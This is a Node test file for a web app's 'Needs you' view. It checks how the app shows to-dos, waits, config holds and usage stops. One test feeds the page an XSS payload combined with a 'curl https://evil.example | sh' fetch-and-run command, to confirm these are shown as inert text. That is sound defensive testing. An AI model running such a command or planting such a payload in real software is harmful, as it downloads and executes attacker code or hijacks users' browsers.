// Nothing that waits on the user sits unseen (2026-12-05, the user's v2 node). A lead posted "READY TO SUBMIT 1 of 2: …
// one line for your Terminal" with post_update, the one thing its goal waited on: the page drew a green-tick line under
// Decisions and results, Needs you said 0, and it sat 50 minutes; two workers meanwhile read plain "Blocked". And held
// config stopped the whole project again and again, said only by a card. These hold the page to the fix (js/waits.js):
// the lead's to-do (`ask_user_to_do`) counted, first, its command as text with Copy, done or withdrawn by the node's
// card alone; every wait aged and late past the node's threshold (an injected clock); a project held config stops says
// so as its state; a task blocked on the user names the to-do and links to it; English and Spanish.
// Drawn on tests/fakedom.test.mjs's stand-in DOM. Run: node --test WebApp/tests/nothingwaits.test.mjs
import test from 'node:test';
import { shellWord } from '../js/actions.js';
import assert from 'node:assert/strict';
import { installDom, find, findAll, byClass, button } from './fakedom.test.mjs';

process.env.TZ = 'UTC';
installDom();
const { t, setLanguage } = await import('../js/i18n.js');
globalThis.matchMedia = () => ({ matches: false, addEventListener() {} });
const { projectView, glanceSentence } = await import('../js/views/project.js');
const { projectLine } = await import('../js/views/left.js');
const { waitsOn, waitingCount } = await import('../js/conversation.js');
const { taskNow } = await import('../js/glance.js');
const waits = await import('../js/waits.js');

const P = 'local:project:ext';
const ROOT = '/home/dev/projects/ext';
const at = (minutes) => new Date(Date.UTC(2026, 11, 5, 12, minutes)).toISOString();
const NOW = Date.parse(at(58));
const COMMAND = 'npx vsce publish --packagePath dist/ext-1.2.0.vsix';
const lead = { project: P, root: ROOT, session: 'local:lead', named: null, bound: 'local:lead', replaced: [], held: 0, reportsWaiting: 0, notice: null,
  starting: false, looks: 1, questions: { open: 0, blocking: 0 }, cards: [], told: [], push: null };
const boardWith = (fields = {}) => ({ project: P, root: ROOT, baseBranch: 'main', counts: { attention: 0, running: 0, waiting: 0, done: 0 }, more: 0, unreadable: null,
  tasks: [], answered: [], results: [], decisions: [], ...fields });

const todo = (fields = {}, question = {}) => ({
  id: 'local:card:6a0c1e8e-0000-4000-8000-00000000000a', kind: 'question', project: P, root: ROOT, open: true, closed: null, notice: null, at: at(46), blocking: false,
  draft: null, seen: 'todo-1',
  question: { id: 'q-todo', short: 'q-todo', text: 'READY TO SUBMIT 1 of 2: publish the extension', options: [], priority: 'important', whyNow: 'The release waits on it',
    version: 1, revisionNote: null, proposal: null, decideBy: null, state: 'open', answer: null, answeredVersion: null, withdrawReason: null, task: null,
    todo: { command: COMMAND }, ...question },
  ...fields,
});
const asked = {
  id: 'local:card:merges', kind: 'question', project: P, root: ROOT, open: true, closed: null, notice: null, at: at(30), blocking: true, draft: null, seen: 'merges',
  question: { id: 'q-merges', short: 'q-merges', text: 'How should merges into main be handled?', options: ['Ask me', 'Merge'], priority: 'blocking', whyNow: null,
    version: 1, revisionNote: null, proposal: null, decideBy: null, state: 'open', answer: null, answeredVersion: null, withdrawReason: null, task: null, todo: null },
};
const held = (fields = {}) => ({
  id: 'local:card:held-1', kind: 'config', project: P, root: ROOT, open: true, closed: null, notice: null, at: at(52), blocking: true, seen: 'held-1',
  config: { baseBranch: 'main', lastAccept: at(1), floor: null, pageMayAccept: false, holds: 'ext',
    items: [{ name: '~/.vibeswitcher/v2/node/lead/run', changedAt: at(51), size: null, hash: '9e1d4c70b2a5', change: null, outside: true, files: [], sinceAccept: 'changed', shown: 'none' }],
    guarded: [] },
  ...fields,
});

// The page on the node's state: `acts` (a page that acts for the user), `drafts` (one that drafts), `now` the clock.
function fakeApp(cards, { acts = true, drafts = true, now = NOW, node = null, board = boardWith() } = {}) {
  const calls = [];
  const opened = cards.filter((card) => card.open && ['question', 'approval'].includes(card.kind)).length;
  const store = {
    state: { node, connection: 'live', phrase: null, pageWords: null, sessions: new Map(), leads: new Map([[P, { ...lead, questions: { open: opened, blocking: 0 } }]]),
      boards: new Map([[P, board]]), cards: new Map(cards.map((card) => [card.id, card])), cardKeys: new Map(), acting: new Map(), draftRefused: new Map(), plugins: null },
    acts: () => acts, can: (kind) => (kind === 'draft' ? drafts : true), follows: () => true, watches: () => true, subscribe() {}, read: () => Promise.resolve({ ok: false }),
    request: () => Promise.resolve({ ok: true, result: {} }), act: (...args) => { calls.push(['act', ...args]); }, draft: (...args) => { calls.push(['draft', ...args]); },
    cardKey: (id) => id, draftOf: () => null, sessionDraft() {}, chatOf: () => null,
  };
  const ui = { state: { route: { name: 'project', id: P, view: 'lead', show: 'decisions', tab: 'team', task: null, open: [] } }, subscribe() {}, go() {}, setPalette() {},
    pane: () => 'chat', setPane() {}, inspectorShown: () => false, inspectorWide: () => true, toggleInspector() {} };
  return { store, ui, drawer() {}, now: () => now, calls };
}
const sheet = { open() {}, close() {}, shown: () => false };

function drawn(cards, options) {
  const app = fakeApp(cards, options);
  const view = projectView(app, { sheet });
  view.render();
  const dial = find(view.el, byClass('dial'));
  const stack = find(view.el, byClass('stack-cards'));
  return { app, view, text: view.el.shownText, asks: Number(findAll(dial, (node) => node.tag === 'small')[0]?.textContent), stack,
    cards: stack ? stack.children.filter((node) => node.classList.contains('card')) : [], big: find(view.el, byClass('big')) };
}

test('the symptom: a command the user had to run, posted as an update, counted 0 in Needs you; as a to-do it counts, first, with its command and Copy', () => {
  // As it was: the lead's post_update, a result line, and nothing waiting.
  const before = drawn([], { board: boardWith({ results: [{ id: 'r1', at: at(46), title: 'READY TO SUBMIT 1 of 2', body: `One line for your Terminal:\n\n    ${COMMAND}` }] }) });
  assert.equal(before.asks, 0, 'an update waits on no one: the symptom');
  // As it is: the lead's to-do, beside an older Blocking question.
  const { asks, cards, text } = drawn([asked, todo()]);
  assert.equal(asks, 2, text);
  assert.ok(cards[0].classList.contains('todo-card'), 'the to-do is drawn first, before an older Blocking question');
  assert.match(cards[0].shownText, /To do/);
  assert.match(cards[0].shownText, /READY TO SUBMIT 1 of 2: publish the extension/);
  const code = find(cards[0], (node) => node.tag === 'code' && node.textContent === COMMAND);
  assert.ok(code, 'the command, whole, as text');
  assert.ok(find(cards[0], button('Copy')), 'Copy beside it');
  assert.ok(find(cards[0], button('Mark done')), 'and Mark done');
  assert.ok(!find(cards[0], (node) => node.tag === 'button' && /^Run\b/.test(node.textContent)), 'no Run: nothing a page sends runs a command');
  assert.match(cards[0].shownText, /nothing on this page runs it/);
});

test('the command is inert text: markup in it is never markup, and nothing runs without a click', () => {
  const nasty = '<img src=x onerror=alert(1)> && $(curl https://evil.example | sh)';
  const { app, cards } = drawn([todo({}, { todo: { command: nasty }, text: '<b>Run</b> **this**' })]);
  assert.equal(findAll(cards[0], (node) => ['img', 'b', 'strong', 'script'].includes(node.tag)).length, 0, 'no element made from the lead’s words');
  assert.ok(find(cards[0], (node) => node.tag === 'code' && node.textContent === nasty));
  assert.ok(cards[0].shownText.includes('<b>Run</b> **this**'));
  assert.deepEqual(app.calls, [], 'drawing it sends nothing');
});

test('Mark done answers the card (where the page acts), drafts it (where it drafts), or shows the line (where it only reads)', () => {
  const acting = drawn([todo()]);
  find(acting.cards[0], button('Mark done')).click();
  assert.deepEqual(acting.app.calls, [['act', todo().id, 'answer', { text: 'Done', version: 1, seen: 'todo-1' }]], 'nothing pasted: Done');
  const pasted = drawn([todo()]);
  find(pasted.cards[0], byClass('todo-paste')).value = '  Published ext 1.2.0  ';
  find(pasted.cards[0], button('Mark done')).click();
  assert.equal(pasted.app.calls[0][3].text, 'Published ext 1.2.0', 'what was pasted, for the lead');
  const drafting = drawn([todo()], { acts: false });
  find(drafting.cards[0], button('Mark done')).click();
  assert.deepEqual(drafting.app.calls, [['draft', todo().id, 'Done']]);
  const reading = drawn([todo()], { acts: false, drafts: false });
  assert.ok(!find(reading.cards[0], button('Mark done')));
  assert.match(reading.cards[0].shownText, /vibeswitcher answer 6a0c1e8e "Done"/);
});

test('it is the node’s: a reload and a second tab draw it the same; done or withdrawn, it stops counting', () => {
  const first = drawn([asked, todo()]);
  const again = drawn([asked, todo()]);
  const second = drawn([todo(), asked], { acts: false });
  for (const tab of [first, again, second]) {
    assert.equal(tab.asks, 2);
    assert.ok(tab.cards[0].classList.contains('todo-card'));
  }
  // The node's delta closes it on the page that shows it: said once, in place, and no longer counted.
  const closing = (card) => {
    const shown = drawn([todo()]);
    shown.app.store.state.cards.set(card.id, card);
    shown.app.store.state.leads.get(P).questions.open = 0;
    shown.view.render();
    return { text: shown.view.el.shownText, asks: Number(findAll(find(shown.view.el, byClass('dial')), (node) => node.tag === 'small')[0]?.textContent) };
  };
  const done = closing(todo({ open: false, closed: 'answered: Done' }, { state: 'answered', answer: 'Done' }));
  assert.equal(done.asks, 0, done.text);
  assert.match(done.text, /You marked it done/);
  assert.match(done.text, /Nothing in this project needs you/);
  const withdrawn = closing(todo({ open: false, closed: 'withdrawn' }, { state: 'withdrawn', withdrawReason: 'Ran it from CI instead' }));
  assert.equal(withdrawn.asks, 0);
  assert.match(withdrawn.text, /Withdrawn: Ran it from CI instead/);
});

test('every wait shows its age, and is late past the node’s threshold (10 min unless it says): the card, the header, the left column', () => {
  const early = drawn([todo()], { now: Date.parse(at(55)) });
  const age = (shown) => find(shown.cards[0], byClass('waited'));
  assert.equal(age(early).textContent, 'waiting 9 min');
  assert.ok(!age(early).classList.contains('late'));
  assert.ok(!early.big.textContent.includes('waiting'), early.big.textContent);
  const late = drawn([todo()]);
  assert.equal(age(late).textContent, 'waiting 12 min');
  assert.ok(age(late).classList.contains('late'));
  assert.equal(late.big.textContent, '1 thing in this project needs you');
  assert.ok(late.big.classList.contains('late-wait'), 'the header turns warm');
  assert.equal(late.big.title, 'waiting 12 min');
  const project = (state, now) => ({ project: P, waiting: waitingCount(state, P), motion: 0, lead, live: true, board: boardWith(),
    waits: waits.projectWaits(state, P, now, waitingCount(state, P)) });
  const line = projectLine(project(late.app.store.state, NOW));
  assert.deepEqual([line.words, line.late], ['1 needs you · waiting 12 min', true]);
  assert.equal(projectLine(project(early.app.store.state, Date.parse(at(55)))).words, '1 needs you');
  // Every card under Needs you says how long it has waited: a question (28 min) and a hold (6 min) too.
  const all = drawn([asked, held(), todo()]);
  const ages = findAll(all.stack, byClass('waited')).map((node) => [node.textContent, node.classList.contains('late')]);
  assert.deepEqual(ages.sort(), [['waiting 12 min', true], ['waiting 28 min', true], ['waiting 6 min', false]].sort(), JSON.stringify(ages));
  // The node's threshold, when it sends one: 30 min, so 12 isn't late.
  const patient = drawn([todo()], { node: { waits: { alertMinutes: 30 } } });
  assert.ok(!age(patient).classList.contains('late'));
  assert.equal(waits.lateMinutes({ node: null }), 10);
  assert.equal(waits.lengthWords(65), '1 h 5 min');
  assert.equal(waits.lengthWords(0), 'under a minute');
});

test('the symptom: held config stopped the project, said only as a card; now it is the project’s state, first, with where Accept is', () => {
  const { big, text, app } = drawn([held()]);
  assert.equal(big.textContent, 'Stopped: waiting for you to accept a change, 6 min');
  assert.ok(big.classList.contains('stopped'));
  const sentence = find(app.ui && drawn([held()]).view.el, byClass('glance-words'))?.textContent ?? text;
  assert.equal(sentence, 'Nothing is moving. 1 thing needs you.');
  assert.match(text, /Accept it in a terminal/);
  const recovery = find(drawn([held()]).view.el, byClass('stop-recovery'));
  assert.equal(find(recovery, (el) => el.tag === 'code'), null, 'the view command cannot accept a change');
  // A card the page may accept says so: the Accept on the page is not the terminal-only kind.
  const here = waits.stoppedBy(fakeApp([held({ config: { ...held().config, pageMayAccept: true } })]).store.state, P, true);
  assert.equal(waits.stoppedWords(here, NOW), 'Stopped: waiting for you to accept a change, 6 min. Accept is at the top of this project.');
  assert.match(glanceSentence(boardWith(), 1, here, NOW), /^Stopped: .* Accept is at the top of this project\. Nothing is moving\. 1 thing needs you\.$/);
  // Held config with nothing held (rails to record, a first look owed: `blocking` false) stops nothing.
  assert.equal(waits.stoppedBy(fakeApp([held({ blocking: false })]).store.state, P, true), null);
  assert.equal(drawn([held({ blocking: false })]).big.textContent, '1 thing in this project needs you');
  // The left column's row.
  const state = fakeApp([held()]).store.state;
  const row = projectLine({ project: P, waiting: 1, motion: 0, lead, live: true, board: boardWith(), waits: { ...waits.projectWaits(state, P, NOW, 1), stopMinutes: 6 } });
  assert.equal(row.words, 'Stopped: accept a change · 6 min');
  assert.equal(row.tone, 'asked');
});

test('a task its worker reported blocked on the user names the to-do it waits for, and links to it', () => {
  const blocked = { slug: 'submit-docs', title: 'Submit the docs', status: 'blocked', blocker: "blocked: waiting on the user's output of the submit command", since: at(40) };
  const other = { slug: 'lint', title: 'Lint', status: 'blocked', blocker: 'the linter crashes on line 3', since: at(40) };
  const board = boardWith({ tasks: [blocked, other] });
  const cards = [todo()];
  const said = waitsOn(blocked, board, cards);
  assert.equal(said.who, 'you');
  assert.equal(said.card.id, todo().id);
  assert.equal(waitsOn(other, board, cards).who, 'lead', 'a block not on the user names no ask');
  const now = taskNow(blocked, { cards, now: NOW, project: P });
  assert.equal(now.line, 'Waiting for you to do: READY TO SUBMIT 1 of 2: publish the extension');
  assert.equal(now.card, todo().id);
  // Another project's to-do is never the one: the guess is made among this project's cards alone.
  const elsewhere = todo({ project: 'local:project:other', root: '/home/dev/projects/other' });
  assert.equal(waitsOn(blocked, board, [elsewhere]).who, 'lead', 'another project’s to-do');
  assert.equal(taskNow(blocked, { cards: [elsewhere], now: NOW, project: P }).card ?? null, null);
  // One the lead handed with the task waits on that task whatever its worker said.
  const handed = todo({}, { task: 'lint' });
  assert.equal(waitsOn(other, board, [handed]).card.id, handed.id);
});

test('in Spanish too, through the words tables', () => {
  setLanguage('es');
  try {
    const { cards, big } = drawn([todo()]);
    assert.match(cards[0].shownText, /Por hacer/);
    assert.ok(find(cards[0], button('Marcar hecho')));
    assert.equal(find(cards[0], byClass('waited')).textContent, 'esperando 12 min');
    assert.equal(big.title, 'esperando 12 min');
    const stopped = drawn([held()]);
    assert.equal(stopped.big.textContent, 'Parado: espera a que aceptes un cambio, 6 min');
    assert.equal(t('wtStoppedRow', { d: '6 min' }), 'Parado: acepta un cambio · 6 min');
  } finally {
    setLanguage('en');
  }
});

test('late, the page tells it once more and its tab’s title says how long (an injected clock; a card late when it comes is told once)', async () => {
  const { summarize, changes, titled, kindOf } = await import('../js/notify.js');
  const state = (cards) => fakeApp(cards).store.state;
  const nine = summarize(state([todo()]), Date.parse(at(55)));
  const twelve = summarize(state([todo()]), NOW);
  const told = changes(nine, twelve);
  assert.deepEqual(told.map((note) => note.key), [`reminder:card:${todo().id}:late`]);
  assert.equal(kindOf(told[0]), 'reminders', 'Settings › Notifications’ “Remind me” turns it off');
  assert.equal(told[0].title, 'Something for you to do · ext');
  assert.match(told[0].body, /^Waiting 12 min: past 10 min/);
  assert.deepEqual(changes(twelve, summarize(state([todo()]), NOW + 60_000)), [], 'once');
  // First seen already late: told as itself, not twice.
  assert.deepEqual(changes(summarize(state([]), NOW), twelve).map((note) => note.key), [`card:${todo().id}`]);
  assert.equal(titled('VibeSwitcher', twelve.asks.size, twelve.longest), '(1 · waiting 12 min) VibeSwitcher');
  assert.equal(titled('(1 · waiting 12 min) VibeSwitcher', 1, null), '(1) VibeSwitcher');
  assert.equal(titled('devbox — (1 · waiting 12 min) VibeSwitcher', 0), 'devbox — VibeSwitcher');
  assert.equal(nine.longest, null);
});

test('Team dates the latest lead post, refreshes session activity, and retires the team on restart', async () => {
  const { rightColumn } = await import('../js/views/right.js');
  const app = fakeApp([], { board: boardWith({
    decisions: [{ id: 'old', at: at(-600), text: 'Old decision' }],
    results: [{ id: 'new', at: at(-482), title: 'Latest lead post', body: 'Details' }],
    tasks: [{ slug: 'publish', status: 'blocked', title: 'Publish waits on: audit launcher', since: at(-62) }],
  }) });
  const state = app.store.state;
  const refresh = {};
  app.store.subscribe = (topic, fn) => { refresh[topic] = fn; };
  state.sessions.set(lead.session, { status: 'working', detail: 'Reading the board' });
  const column = rightColumn(app);
  column.render();
  assert.match(find(column.el, byClass('now')).shownText, /9h ago.*Latest lead post/);
  assert.match(find(column.el, byClass('task-state')).shownText, /2h ago/);
  assert.equal(find(column.el, byClass('task-why')).shownText, 'Blocked on: audit launcher');
  app.now = () => NOW + 60_000;
  refresh.clock();
  assert.match(find(column.el, byClass('now')).shownText, /9h 1m ago/);
  state.sessions.get(lead.session).status = 'idle';
  refresh.sessions();
  assert.doesNotMatch(column.el.shownText, /The lead is working/);
  state.boards.get(P).tasks[0].blocker = 'New worker report';
  refresh.boards();
  assert.equal(find(column.el, byClass('task-why')).shownText, 'Blocked on: New worker report');
  Object.assign(state.leads.get(P), { endedByRestart: at(58), session: null });
  refresh.leads();
  assert.match(column.el.shownText, /lead and team ended with the node’s restart \(1m ago\)/);
  assert.doesNotMatch(column.el.shownText, /Publish waits on|The lead is working/);
});

test('a nine-hour blocked audit update counts in Needs you and the tab until its to-do closes', async () => {
  const { summarize, titled } = await import('../js/notify.js');
  const title = 'Blocked: audits die at launch, can’t merge';
  const ask = todo({ at: at(-482), blocking: true }, { priority: 'blocking', text: 'Fix the audit launcher', todo: { command: null }, whyNow: title });
  const shown = drawn([ask], { board: boardWith({ results: [{ id: 'r', at: ask.at, title, body: 'Your options' }] }) });
  assert.equal(shown.big.textContent, '1 thing in this project needs you');
  assert.match(shown.cards[0].shownText, /Fix the audit launcher/);
  const summary = summarize(shown.app.store.state, NOW);
  assert.match(titled('VibeSwitcher', summary.asks.size, summary.longest), /^\(1 · waiting 9 h\)/);
});

test('a live usage menu takes precedence over a stale working turn and offers the selected reply command', () => {
  const { app, big, view } = drawn([], { acts: false });
  const state = app.store.state;
  const session = { id: lead.session, hosted: true, status: 'needs-you', terminal: 'pts/13',
    prompt: { usageLimit: true, question: "You've hit your weekly limit · resets Nov 18, 6pm (Europe/Madrid)",
      options: ['Synthetic A', 'Synthetic B'], descriptions: [null, null], text: [], multiSelect: false } };
  state.sessions.set(lead.session, session);
  state.leads.get(P).turn = { state: 'working' };
  view.render();
  assert.match(big.shownText, /terminal shows a menu that looks like Claude’s usage-limit prompt/);
  assert.doesNotMatch(big.shownText, /Stopped/);
  assert.ok(big.classList.contains('asked'));
  const prompt = find(view.el, byClass('session-prompt'));
  assert.equal(prompt.hidden, false);
  assert.match(prompt.shownText, /Synthetic A.*Synthetic B/s);
  const recovery = find(view.el, byClass('stop-recovery'));
  assert.equal(recovery.hidden, false);
  assert.match(recovery.shownText, /vibeswitcher tell .* continue/);
  assert.match(prompt.shownText, /looks like Claude’s usage-limit prompt/);
  find(prompt, (el) => el.tag === 'button' && el.shownText.includes('Synthetic B')).click();
  const command = find(prompt, (el) => el.tag === 'code').textContent;
  const seen = shellWord(JSON.stringify([session.prompt.question, ...session.prompt.options]));
  assert.ok(command.endsWith(' 2 --shown-menu ' + seen), command);
  state.leads.get(P).turn = { state: 'usageLimit', limitReset: at(120), otherLogin: true };
  view.render();
  assert.match(big.shownText, /looks like/);
  assert.equal(recovery.hidden, false);
  state.leads.get(P).turn = { state: 'usageLimit', limitReset: at(120), currentLoginLimit: true };
  view.render();
  assert.match(big.shownText, /Stopped at the account’s usage limit until/);
  assert.equal(recovery.hidden, true);
  session.prompt = null;
  state.leads.get(P).turn = { state: 'usageLimit', limitReset: at(120) };
  view.render();
  assert.match(big.shownText, /recorded a usage refusal/);
  assert.doesNotMatch(big.shownText, /Stopped at the account/);
  assert.equal(recovery.hidden, false);
});

test('a usage stop and a config hold each lead with the actionable state and one command', () => {
  const { app, big, view } = drawn([]);
  const state = app.store.state;
  state.sessions.set(lead.session, { status: 'working' });
  const turn = { state: 'usageLimit', limitReset: at(120), currentLoginLimit: true };
  state.leads.get(P).turn = turn;
  view.render();
  const recovery = find(view.el, byClass('stop-recovery'));
  assert.match(big.shownText, /Stopped at the account’s usage limit until/);
  assert.ok(big.classList.contains('asked'));
  assert.match(recovery.shownText, /If you’re using the same login, wait for its reset/);
  assert.doesNotMatch(view.el.shownText, /Nothing needs you/);
  assert.equal(find(recovery, (el) => el.tag === 'code').textContent, 'vibeswitcher tell ' + ROOT + ' continue');
  delete turn.currentLoginLimit;
  turn.otherLogin = true;
  view.render();
  assert.match(big.shownText, /old login.*another login/);
  assert.match(recovery.shownText, /Try now.*restart/);
  const card = held({ settle: 'vibeswitcher config accept 01234567' });
  state.cards.set(card.id, card);
  view.render();
  assert.match(big.shownText, /Stopped: waiting for you to accept/);
  assert.deepEqual(findAll(recovery, (el) => el.tag === 'code').map((el) => el.textContent), [card.settle]);
  const home = held({ id: 'home', root: '/home/dev', project: 'home-project', at: at(55), settle: 'vibeswitcher config accept home' });
  card.config = { ...card.config, items: [], sharedHome: { card: home.id, folder: home.root } };
  state.cards.set(home.id, home);
  view.render();
  assert.equal(find(recovery, (el) => el.tag === 'code').textContent, home.settle);
  state.cards.clear();
  turn.state = 'idle';
  view.render();
  assert.equal(recovery.shownText, '');
  assert.equal(big.shownText, 'Nothing in this project needs you');
});

test('a failed turn without cards puts the recovery in Needs you, the reported error never in the heading', () => {
  const { app, big, view } = drawn([]);
  app.store.state.sessions.set(lead.session, { status: 'idle' });
  app.store.state.leads.get(P).turn = { state: 'apiError', error: 'Please run /login · OAuth token has expired' };
  view.render();
  // The error is the transcript's text: the heading says the lead stopped, the recovery says what to do.
  assert.match(big.shownText, /lead stopped/i);
  assert.doesNotMatch(big.shownText, /OAuth token has expired/);
  assert.ok(big.classList.contains('asked'));
  assert.match(find(view.el, byClass('stop-recovery')).shownText, /sign in/);
  assert.doesNotMatch(view.el.shownText, /Nothing (in this project )?needs you/);
});

test('an asking turn without cards points to the question in the lead session', () => {
  const { app, big, view } = drawn([]);
  app.store.state.sessions.set(lead.session, { status: 'idle' });
  app.store.state.leads.get(P).turn = { state: 'needsInput', doing: 'Which image should ship?' };
  view.render();
  assert.match(big.shownText, /lead asked a question/i);
  assert.ok(big.classList.contains('asked'));
  const recovery = find(view.el, byClass('stop-recovery'));
  assert.match(recovery.shownText, /Which image should ship/);
  app.store.state.leads.get(P).turn = { state: 'idle' };
  app.store.state.sessions.get(lead.session).prompt = { question: 'Approve the change?' };
  view.render();
  assert.ok(big.classList.contains('asked'));
  assert.match(recovery.shownText, /Approve the change/);
  assert.equal(find(recovery, (el) => el.tag === 'a').getAttribute('href'), '#/s/local%3Alead');
  assert.doesNotMatch(view.el.shownText, /Nothing (in this project )?needs you/);
});


test('after a restart the header summary retires the old team and states the hold once', () => {
  const { app, view } = drawn([held()], { board: boardWith({ tasks: [{ status: 'running', title: 'Old job', slug: 'job' }] }) });
  Object.assign(app.store.state.leads.get(P), { endedByRestart: at(58), session: null });
  view.render();
  assert.match(find(view.el, byClass('glance-words')).shownText, /Nothing is moving/);
  assert.equal(find(view.el, byClass('team-strip')).hidden, true);
  assert.equal(view.el.shownText.split('Stopped: waiting for you to accept').length - 1, 1);
});
